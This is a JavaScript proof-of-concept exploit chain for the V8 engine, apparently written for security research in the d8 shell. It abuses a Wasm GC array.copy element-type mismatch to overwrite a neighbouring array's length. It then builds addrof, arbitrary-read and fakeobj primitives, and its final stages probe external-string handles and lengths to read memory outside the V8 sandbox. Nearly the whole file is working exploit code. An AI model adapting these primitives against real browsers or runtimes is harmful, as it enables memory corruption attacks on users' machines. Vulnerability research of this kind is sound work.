// Test-only *end-to-end* chain for the V8 15.8.62.94 Wasm GC array.copy
// TypeInfo/stride mismatch, run in isolated x64 d8 (--sandbox-testing,
// --allow-natives-syntax, v8_enable_memory_corruption_api).
//
// Stage 1  i8 array.copy helper writes exactly `length` bytes (control).
// Stage 2  Flipping only WasmTypeInfo.canonical_element_type to externref makes
//          the reference path advance one 4-byte tagged slot per element, so the
//          write spans 4 * length bytes: a 3x overflow of the physical payload.
// Stage 3  Aim that span at the neighbour object's header: keep its Map, enlarge
//          its raw int32 length. Result: a huge, byte-granular window.
// Stage 4  Drive the window with pure Wasm (get_u8/set_u8) to
//            - read a JSArray `elements` pointer,
//            - addrof a JS object (compare with the test-only oracle),
//            - follow the pointer to read that object's Map (arbitrary read),
//            - overwrite the JSArray slot with another object's pointer and
//              observe JS return it (fakeobj).
// Stage 5  Restore the victim header and the TypeInfo so the heap is sane again.

d8.file.execute('pocs/lib/wasm-module-builder.js');

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.MemoryView !== 'function') {
  throw new Error('requires the sandbox-testing memory corruption API');
}

const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
const off = (o) => Sandbox.getAddressOf(o);
const r32 = (o) => memory.getUint32(o, true);
const w32 = (o, v) => memory.setUint32(o, v, true);
const r8 = (o) => memory.getUint8(o);

const LEN_SRC = 512, LEN_A = 64, LEN_B = 64, LEN_S = 512, LEN_T = 65536;

const builder = new WasmModuleBuilder();
const $u8 = builder.addArray(kWasmI8, {mutability: true});
const $ref = builder.addArray(kWasmExternRef, {mutability: true});
const refT = wasmRefType($u8);

builder.addFunction('alloc_u8', makeSig([kWasmI32], [refT]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $u8])
    .exportFunc();
builder.addFunction('alloc_ref', makeSig([kWasmI32], [wasmRefType($ref)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $ref])
    .exportFunc();
builder.addFunction('copy_u8',
    makeSig([refT, kWasmI32, refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kExprLocalGet, 3, kExprLocalGet, 4, kGCPrefix, kExprArrayCopy,
              $u8, $u8])
    .exportFunc();
builder.addFunction('get_u8', makeSig([refT, kWasmI32], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kGCPrefix, kExprArrayGetU,
              $u8])
    .exportFunc();
builder.addFunction('set_u8', makeSig([refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kGCPrefix, kExprArraySet, $u8])
    .exportFunc();
builder.addFunction('len_u8', makeSig([refT], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayLen])
    .exportFunc();

const x = builder.instantiate().exports;

// Allocation order matters: A and B must be adjacent, everything the window has
// to reach is allocated after B, and all of it happens before the flip so the
// young generation is never collected afterwards.
const src = x.alloc_u8(LEN_SRC);
const A = x.alloc_u8(LEN_A);
const B = x.alloc_u8(LEN_B);
const S = x.alloc_u8(LEN_S);
const T = x.alloc_u8(LEN_T);
const sentinel = {mark: 'one'};
const sentinel2 = {mark: 'two'};
const holder = [sentinel];
const refProbe = x.alloc_ref(1);
// Two uncached external strings (requires --use-external-strings): their
// character payload lives outside the sandbox and is reached through an
// external-pointer-table handle stored inside the object.
const extA = read('pocs/lib/wasm-module-builder.js');
const extB = read('pocs/lib/wasm-module-builder.js');

// Drain the young generation *before* the flip: afterwards the heap must not be
// collected while the i8 map claims reference elements, and a fresh semi-space
// gives the remaining prints enough room to avoid a scavenge entirely.
%CollectGarbage(null);

const oSrc = off(src), oA = off(A), oB = off(B), oT = off(T), oR = off(refProbe);
const oHolder = off(holder), oSentinel = off(sentinel);
print('LAYOUT src=' + oSrc + ' A=' + oA + ' B=' + oB + ' T=' + oT +
      ' holder=' + oHolder + ' sentinel=' + oSentinel);

x.set_u8(A, 0, 0x5a);
let header = -1;
for (let h = 0; h <= 32; h++) if (r8(oA + h) === 0x5a) { header = h; break; }
let lenField = -1;
for (let k = 0; k <= 16; k += 4) if (r32(oA + k) === LEN_A) { lenField = k; break; }
const mapA = r32(oA), mapB = r32(oB);
const target = oB - oA - header;
print('GEOMETRY header=' + header + ' lenField=' + lenField +
      ' deltaAB=' + (oB - oA) + ' target=' + target);
if (header < 0 || lenField < 0 || target < 0) {
  throw new Error('geometry not resolved');
}

// Stage 1: control, the untouched i8 helper stays inside the payload.
for (let i = 0; i < LEN_SRC; i++) x.set_u8(src, i, 0x11);
x.copy_u8(A, 0, src, 0, LEN_A);
let span = 0;
while (span < 400 && r8(oA + header + span) === 0x11) span++;
print('STAGE1 controlSpan=' + span + ' expected=' + LEN_A +
      ' neighbourIntact=' + (r32(oB) === mapB && r32(oB + lenField) === LEN_B));

const refMap = r32(oR);
const refTi = r32(refMap + 0x14 - 1);
const refElem = r32(refTi + 0x8 - 1);
const ti = r32(mapA + 0x14 - 1);
const oldElem = r32(ti + 0x8 - 1);
print('META refElem=' + refElem + ' oldElem=' + oldElem);

// Stage 2/3: craft the source payload, then flip and copy.
const kHuge = 0x00100000;            // 1 Mi elements: covers the whole neighbour area
function put32(at, v) {
  for (let i = 0; i < 4; i++) x.set_u8(src, at + i, (v >>> (8 * i)) & 0xff);
}
for (let i = 0; i < LEN_SRC; i++) x.set_u8(src, i, 0);
put32(target, mapB);
put32(target + lenField, kHuge);
const n = Math.max(21, Math.ceil((target + lenField + 4) / 4) + 1);
print('STAGE2 n=' + n + ' span=' + (4 * n) + ' huge=' + kHuge);

%WasmTierUpFunction(x.copy_u8);
w32(ti + 0x8 - 1, refElem);
print('FLIPPED');
x.copy_u8(A, 0, src, 0, n);
print('STAGE3 header=[' + r32(oB) + ',' + r32(oB + 4) + ',' + r32(oB + 8) + ']' +
      ' mapOk=' + (r32(oB) === mapB) +
      ' lenOk=' + (r32(oB + lenField) === kHuge) +
      ' wasmLen=' + x.len_u8(B));
if (r32(oB) !== mapB || r32(oB + lenField) !== kHuge) {
  throw new Error('length hijack failed');
}

// Put the element type back to i8 so that array.get/set use a 1-byte stride (a
// reference-typed TypeInfo makes them advance 4 bytes per index) and so that GC
// would never walk the byte payloads as pointers. The enlarged length stays.
w32(ti + 0x8 - 1, oldElem);
print('TYPEINFO_RESTORED typeInfoOk=' + (r32(ti + 0x8 - 1) === oldElem) +
      ' wasmLen=' + x.len_u8(B));

// Stage 4: everything below uses only Wasm get_u8/set_u8 through the window.
const base = oB + header;

// Calibrate the window against the test-only memory view: plant a marker at a
// known address and find the index that returns it. delta is 0 if the array's
// element addressing matches the cage offsets, non-zero otherwise.
const calAddr = oT + header + 12345;
memory.setUint32(calAddr, 0xcafebabe, true);
let calIdx = -1;
for (let i = 0; i + 1 < 0x100000; i++) {
  if ((x.get_u8(B, i) & 0xff) === 0xbe && (x.get_u8(B, i + 1) & 0xff) === 0xba) {
    calIdx = i;
    break;
  }
}
const delta = calIdx < 0 ? 0 : calIdx - (calAddr - base);
print('CAL marker=' + calAddr + ' index=' + calIdx + ' delta=' + delta +
      ' mapped=' + (calIdx >= 0));

function tryRead(i) { try { return 'R' + (x.get_u8(B, i) & 0xff); } catch (e) { return 'X'; } }
function tryWrite(i) { try { x.set_u8(B, i, 0x7e); return 'W'; } catch (e) { return 'X'; } }
print('STAGE3 fields=[' + r32(oB) + ',' + r32(oB + 4) + ',' + r32(oB + 8) + ']');
print('STAGE3 reads 0=' + tryRead(0) + ' 63=' + tryRead(63) + ' 64=' + tryRead(64) +
      ' 1000=' + tryRead(1000) + ' 65535=' + tryRead(65535) +
      ' 351816=' + tryRead(351816) + ' 1048576=' + tryRead(1048576));
print('STAGE3 write1000=' + tryWrite(1000) + ' readBack=' + tryRead(1000));
function wread32(addr) {
  let v = 0;
  try {
    for (let k = 0; k < 4; k++) {
      v |= (x.get_u8(B, addr - base - delta + k) & 0xff) << (8 * k);
    }
  } catch (e) {
    return -1;
  }
  return v >>> 0;
}
function wwrite32(addr, v) {
  try {
    for (let k = 0; k < 4; k++) {
      x.set_u8(B, (addr - base - delta) + k, (v >>> (8 * k)) & 0xff);
    }
    return true;
  } catch (e) {
    return false;
  }
}

const words = [];
for (let k = 0; k < 4; k++) words.push(wread32(oHolder + 4 * k));
print('STAGE4 holderWords=' + words.join(',') +
      ' oracleElems=' + r32(oHolder + 8) + ' base=' + base + ' oHolder=' + oHolder);

const elemsField = oHolder + 8;          // JSArray::elements
const elems = wread32(elemsField);        // compressed tagged pointer
const slot0 = elems - 1 + 8;              // FixedArray element 0
const addrof = elems > 0 ? wread32(slot0) : -2;
print('STAGE4 elems=' + elems + ' slot0=' + slot0 + ' addrof=' + addrof +
      ' oracle=' + (oSentinel + 1) + ' match=' + (addrof === oSentinel + 1));

const objMap = addrof > 0 ? wread32(addrof - 1) : -2;
print('STAGE4 followedMap=' + objMap + ' oracleMap=' + r32(oSentinel) +
      ' match=' + (objMap === r32(oSentinel)));

const planted = wwrite32(slot0, off(sentinel2) + 1);
print('STAGE4 fakeobj wrote=' + planted + ' holder[0]===sentinel2 -> ' +
      (holder[0] === sentinel2));

// Stage 6 probe: does the external-pointer handle stored inside an uncached
// external string go through a checked table lookup? If the handle is bounds- or
// tag-checked we should see V8 abort/refuse; if not, the character load will
// reach an address of our choosing outside the sandbox.
const oEA = off(extA), oEB = off(extB);
const wa = [], wb = [];
for (let k = 0; k < 6; k++) { wa.push(r32(oEA + 4 * k)); wb.push(r32(oEB + 4 * k)); }
print('EXT addrA=' + oEA + ' base=' + base + ' reach=' + (oEA - base) +
      ' wordsA=' + wa.join(',') + ' wordsB=' + wb.join(','));
let hIdx = -1;
for (let k = 0; k < 6; k++) {
  if (wa[k] !== wb[k] && wa[k] < 0x1000000 && wb[k] < 0x1000000) { hIdx = k; break; }
}
print('EXT handleIndex=' + hIdx + ' handle=' + (hIdx >= 0 ? wa[hIdx] : -1));
if (hIdx >= 0) {
  const orig = wa[hIdx];
  let r = '';
  const at = oEA + 4 * hIdx;
  w32(at, 0x0fffff00);
  try { r = String.prototype.charCodeAt.call(extA, 0); } catch (e) { r = 'throw:' + e; }
  print('EXT hugeHandle -> ' + r);
  w32(at, orig);
  let r2 = '';
  try { r2 = String.prototype.charCodeAt.call(extA, 0); } catch (e) { r2 = 'throw:' + e; }
  print('EXT restored -> ' + r2);
}

// The character buffer of an uncached external string lives outside the sandbox.
// Its length is trusted in-cage metadata, so widen it and read past the buffer:
// if the access is not stopped, this reaches host memory outside the cage.
const oobLen = wa[2];
if (oobLen === extA.length && oobLen > 0) {
  const idx = oobLen + 0x1000;
  w32(oEA + 8, oobLen + 0x20000);
  let r3 = '';
  try { r3 = String.prototype.charCodeAt.call(extA, idx); } catch (e) { r3 = 'throw:' + e; }
  print('EXT oobLength len=' + (oobLen + 0x20000) + ' idx=' + idx + ' -> ' + r3);
  w32(oEA + 8, oobLen);
  print('EXT lengthRestored=' + r32(oEA + 8));
}

// Stage 5: undo the corruption so the heap stays consistent. The reference path
// is needed again for the wide write, so flip, copy and flip back.
for (let i = 0; i < LEN_SRC; i++) x.set_u8(src, i, 0);
put32(target, mapB);
put32(target + lenField, LEN_B);
w32(ti + 0x8 - 1, refElem);
x.copy_u8(A, 0, src, 0, n);
w32(ti + 0x8 - 1, oldElem);
print('STAGE5 mapOk=' + (r32(oB) === mapB) +
      ' lenOk=' + (r32(oB + lenField) === LEN_B) +
      ' typeInfoOk=' + (r32(ti + 0x8 - 1) === oldElem) +
      ' wasmLen=' + x.len_u8(B));
print('DONE_NO_CRASH');